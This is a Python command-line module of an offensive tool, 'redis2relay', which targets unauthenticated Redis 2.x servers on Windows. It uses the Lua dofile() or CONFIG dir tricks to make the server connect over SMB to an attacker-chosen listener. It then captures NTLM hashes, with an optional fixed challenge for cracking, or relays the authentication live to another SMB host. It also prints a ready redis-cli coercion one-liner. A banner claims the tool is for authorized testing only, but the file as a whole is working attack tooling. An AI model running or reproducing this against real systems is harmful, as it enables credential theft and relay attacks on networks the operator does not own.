"""redis2relay CLI: check | capture | listen | relay."""
import argparse
import asyncio
import binascii
import json
import os
import sys
import time

from . import __version__
from . import smb, ntlm
from .redisclient import RedisClient

BANNER = r"""
   ____                   ____               _    _
  |  _ \ ___ _ __  _   _ |  _ \ ___  _   _ | | _(_) ___
  | |_) / _ \ '_ \| | | || |_) / _ \| | | || |/ / |/ _ \
  |  _ <  __/ | | | |_| ||  _ < (_) | |_| ||   <| |  __/
  |_| \_\___|_| |_|\__, ||_| \_\___/ \__,_|_|\_\_|\___|
                   |___/  v%s  (authorized testing only)
""" % __version__


def build_parser():
    p = argparse.ArgumentParser(
        prog="redis2relay",
        description="Coerce & capture/relay NTLM from exposed Redis 2.x on "
                    "Windows (MSOpenTech builds).")
    p.add_argument("-V", "--version", action="version",
                   version="redis2relay %s" % __version__)
    sub = p.add_subparsers(dest="mode", required=True)

    def common(sp, req_rhost=True):
        sp.add_argument("--rhost", required=req_rhost, help="Redis target IP")
        sp.add_argument("--rport", type=int, default=6379)
        sp.add_argument("--listen-ip", required=True,
                        help="interface IP victims will connect back to")
        sp.add_argument("--ports", default="445,139",
                        help="SMB listener ports (default 445,139; 139 "
                             "matters for legacy CRT/SFU redirector stacks)")

    sp = sub.add_parser("check", help="fingerprint Redis")
    sp.add_argument("--rhost", required=True)
    sp.add_argument("--rport", type=int, default=6379)
    sp.add_argument("--json", action="store_true")

    sp = sub.add_parser("capture",
                        help="listen + auto-fire coercion + dump hashes")
    common(sp)
    sp.add_argument("--method", default="dofile",
                    choices=["dofile", "config-dir"])
    sp.add_argument("--challenge", default=None,
                    help="fixed 16-hex server challenge "
                         "(v1 DES tables: 1122334455667788)")
    sp.add_argument("--outdir", default=".")
    sp.add_argument("--ti", default=None,
                    help="target-info AV pairs 'DOMAIN,NETBIOS,FQDN' shown "
                         "in the Type2 (cosmetic for v2 captures; helps "
                         "clients pick v2)")
    sp.add_argument("--wait", type=int, default=120,
                    help="seconds to wait for a capture (default 120)")
    sp.add_argument("--retrigger", type=int, default=30,
                    help="re-fire coercion every N seconds while waiting")

    sp = sub.add_parser("listen",
                        help="capture server only (manual coercion)")
    common(sp, req_rhost=False)
    sp.add_argument("--challenge", default=None)
    sp.add_argument("--outdir", default=".")
    sp.add_argument("--ti", default=None,
                    help="target-info AV pairs 'DOMAIN,NETBIOS,FQDN'")

    sp = sub.add_parser("relay",
                        help="native relay: victim auth -> SMB target "
                             "(no impacket). Signing-required targets will "
                             "reject the relayed session by design.")
    common(sp)
    sp.add_argument("--target", required=True, help="SMB target ip[:port]")
    sp.add_argument("--method", default="dofile",
                    choices=["dofile", "config-dir"])
    return p


async def cmd_check(args):
    rc = RedisClient(args.rhost, args.rport)
    info = await rc.info_server()
    if info is None:
        print("[-] no Redis at %s:%d (or auth required and INFO denied)"
              % (args.rhost, args.rport))
        sys.exit(1)
    d = dict(info)
    d["requires_auth"] = await rc.requires_auth()
    if args.json:
        print(json.dumps(d, indent=2))
    else:
        print("Redis      : %s:%d" % (args.rhost, args.rport))
        for k in ("redis_version", "os", "redis_mode", "arch_bits",
                  "process_id", "run_id", "requires_auth"):
            if k in d:
                print("%-11s: %s" % (k, d[k]))
        win = "Windows" in d.get("os", "")
        v2 = int(d.get("redis_version", "0").split(".")[0]) < 4
        if win and v2 and not d["requires_auth"]:
            print("[+] vulnerable profile: unauth Redis %s on Windows -- "
                  "dofile() coercion should work"
                  % d.get("redis_version"))
    return d


async def cmd_capture(args, listen_only=False):
    challenge = binascii.unhexlify(args.challenge) if args.challenge \
        else os.urandom(8)
    ti = tuple((args.ti.split(",") + ["", ""])[:3]) if args.ti else None
    sink = smb.CaptureSink(challenge, outdir=args.outdir, target_info=ti)
    ports = [int(x) for x in args.ports.split(",")]
    servers = await smb.serve(args.listen_ip, ports,
                              lambda st, peer: lambda: smb.CaptureConnection(
                                  st, sink).run(), None)
    if listen_only:
        print("[*] listen-only; coerce manually, e.g.")
        print("    redis-cli -h %s eval \"dofile('//%s/share')\" 0"
              % (args.rhost or "<redis-ip>", args.listen_ip))
        await asyncio.Event().wait()

    rc = RedisClient(args.rhost, args.rport)
    async def trigger():
        reply = await rc.coerce(args.method, args.listen_ip)
        print("[*] coercion reply: %s" % (reply or "").strip())
        if reply and "Invalid argument" in reply:
            print("[!] EINVAL: client refused the path (seen when a "
                  "competing SMB server answered badly); ensure no other "
                  "listener owns 445/139")
    await trigger()
    deadline = time.time() + args.wait
    n = 0
    while time.time() < deadline and not sink.captures:
        await asyncio.sleep(args.retrigger)
        n += 1
        if n * args.retrigger < args.wait:
            await trigger()
    print("[*] done. %d capture(s). hashes in %s"
          % (len(sink.captures), args.outdir))


async def cmd_relay(args):
    host, _, port = args.target.partition(":")
    port = int(port or 445)

    tfr = 0xFE if port == 445 else 0x00  # 139 target would need NBT
                                         # session-request first (unsupported)
    async def factory(stream, peer):
        async def run():
            tr, tw = await asyncio.open_connection(host, port)
            await smb.RelayConnection(stream, tr, tw, tfr).run()
        return run
    ports = [int(x) for x in args.ports.split(",")]
    await smb.serve(args.listen_ip, ports, factory, None)
    rc = RedisClient(args.rhost, args.rport)
    reply = await rc.coerce(args.method, args.listen_ip)
    print("[*] coercion reply: %s" % (reply or "").strip())
    print("[*] relaying live auth to %s:%d (Ctrl-C to stop)" % (host, port))
    await asyncio.Event().wait()


def main(argv=None):
    print(BANNER)
    args = build_parser().parse_args(argv)
    if args.mode == "check":
        asyncio.run(cmd_check(args))
    elif args.mode == "capture":
        asyncio.run(cmd_capture(args))
    elif args.mode == "listen":
        asyncio.run(cmd_capture(args, listen_only=True))
    elif args.mode == "relay":
        asyncio.run(cmd_relay(args))
